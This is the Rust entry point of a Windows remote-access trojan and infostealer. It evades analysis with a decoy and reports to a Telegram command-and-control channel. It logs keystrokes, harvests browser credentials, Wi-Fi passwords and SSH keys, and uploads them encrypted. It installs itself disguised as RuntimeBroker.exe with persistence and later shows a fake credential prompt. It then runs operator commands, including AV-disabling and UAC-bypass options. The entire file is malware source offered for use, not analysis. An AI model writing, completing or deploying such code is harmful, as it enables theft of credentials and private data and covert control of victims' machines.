#![cfg_attr(not(debug_assertions), windows_subsystem = "windows")]
#![allow(unused_imports, dead_code, unused_variables, unused_mut, unused_must_use)]

mod config;
mod c2;
mod stealth;
mod elevation;
mod lateral;
mod persistence;
mod delivery;
mod execution;
mod payload;
mod utils;

use config::Config;
use c2::telegram::TelegramC2;
use payload::keylogger::Keylogger;
use utils::crypto::CryptoEngine;

fn main() {
    // Initialize debug logging (only active when PC_DEBUG=1)
    utils::debug_log::init();
    utils::debug_log::log("main() started");

    // ═══════════════════════════════════════════
    // Phase 0: Anti-analysis (lightweight only)
    // ═══════════════════════════════════════════
    utils::debug_log::log("Running anti-analysis checks...");
    if !utils::anti_analysis::is_safe_environment() {
        decoy();
        return;
    }

    // ═══════════════════════════════════════════
    // Phase 1: Load config
    // ═══════════════════════════════════════════
    let config = Config::load();

    // ═══════════════════════════════════════════
    // Phase 2: Connect to C2 FIRST — before any risky operations
    //          This way we get feedback even if something crashes later
    // ═══════════════════════════════════════════
    utils::debug_log::log("Initializing Telegram C2...");
    let mut c2 = TelegramC2::new(&config);
    c2.register();
    utils::debug_log::log("C2 registered successfully");

    // ═══════════════════════════════════════════
    // Phase 3: Start keylogger (safe, no system modification)
    // ═══════════════════════════════════════════
    let keylogger = Keylogger::new();
    let _kl = keylogger.start();

    c2.send_message(&format!("`[{}] Keylogger started`", c2.session_id()));

    // ═══════════════════════════════════════════
    // Phase 4: Initial data theft (read-only, safe)
    // ═══════════════════════════════════════════
    let stolen = match std::panic::catch_unwind(|| {
        payload::infostealer::steal_everything()
    }) {
        Ok(data) => {
            c2.send_message(&format!(
                "`[{}] Harvest: {} browser creds, {} wifi, {} ssh keys`",
                c2.session_id(),
                data.browser_creds.len(),
                data.harvest.wifi.len(),
                data.harvest.ssh_keys.len(),
            ));
            Some(data)
        }
        Err(_) => {
            c2.send_message(&format!("`[{}] Harvest had errors (partial data)`", c2.session_id()));
            None
        }
    };

    // Upload stolen data if available
    if let Some(ref data) = stolen {
        let crypto = CryptoEngine::new(&config.encryption_key);
        if let Ok(json) = serde_json::to_string(data) {
            let encrypted = crypto.seal(json.as_bytes());
            c2.upload_file("initial_harvest.enc", &encrypted);
        }
    }

    // ═══════════════════════════════════════════
    // Phase 5: Persistence (low risk)
    // ═══════════════════════════════════════════
    let install_path = install_self();
    let persist_ok = persistence::ntuser_man::install(&install_path);
    c2.send_message(&format!(
        "`[{}] Persistence: {}`",
        c2.session_id(),
        if persist_ok { "installed" } else { "fallback used" }
    ));

    // ═══════════════════════════════════════════
    // NOTE: Stealth operations (ETW blind, ntdll unhook, AMSI patch,
    //       ACL blocking, UAC bypass) are NOW command-driven only.
    //       They are NOT run automatically to prevent crashing the host.
    //       Use: !<sid> stealth   — to enable stealth
    //            !<sid> killav    — to block defender
    //            !<sid> elevate   — to try UAC bypass
    // ═══════════════════════════════════════════

    // ═══════════════════════════════════════════
    // Phase 6: Delayed toast phishing (5 min delay)
    // ═══════════════════════════════════════════
    std::thread::spawn(|| {
        std::thread::sleep(std::time::Duration::from_secs(300));
        delivery::toast_phishing::credential_prompt();
    });

    // ═══════════════════════════════════════════
    // Phase 7: Main C2 loop
    // ═══════════════════════════════════════════
    let crypto = CryptoEngine::new(&config.encryption_key);
    let keylog_interval = std::time::Duration::from_secs(120);
    let mut last_dump = std::time::Instant::now();

    loop {
        // Kill date check
        let now = std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .unwrap_or_default()
            .as_secs();
        if now > config.kill_date {
            c2.self_destruct();
            break;
        }

        // Periodic keylog drain
        if last_dump.elapsed() >= keylog_interval {
            let keys = keylogger.drain();
            if !keys.is_empty() {
                let enc = crypto.seal(keys.as_bytes());
                c2.upload_file("keylog.enc", &enc);
            }
            last_dump = std::time::Instant::now();
        }

        // Poll and execute commands
        if let Some(commands) = c2.poll_commands() {
            utils::debug_log::log_tagged("C2", &format!("Received {} commands", commands.len()));
            for cmd in commands {
                let result = c2.dispatch(cmd);
                utils::debug_log::log_tagged("C2", &format!("Result: {}", &result[..result.len().min(200)]));
                c2.send_result(&result);
            }
        }

        let sleep = c2.jittered_sleep();
        std::thread::sleep(std::time::Duration::from_millis(sleep));
    }
}

fn install_self() -> String {
    let app_data = std::env::var("APPDATA").unwrap_or_default();
    let dir = format!("{}\\Microsoft\\Windows\\RuntimeBroker", app_data);
    let _ = std::fs::create_dir_all(&dir);
    let dest = format!("{}\\RuntimeBroker.exe", dir);
    if let Ok(current) = std::env::current_exe() {
        let s = current.to_string_lossy().to_string();
        if s != dest {
            let _ = std::fs::copy(&current, &dest);
        }
    }
    dest
}

fn decoy() {
    println!("Windows Runtime Broker - Version 10.0.26100.1");
    std::thread::sleep(std::time::Duration::from_secs(3));
}
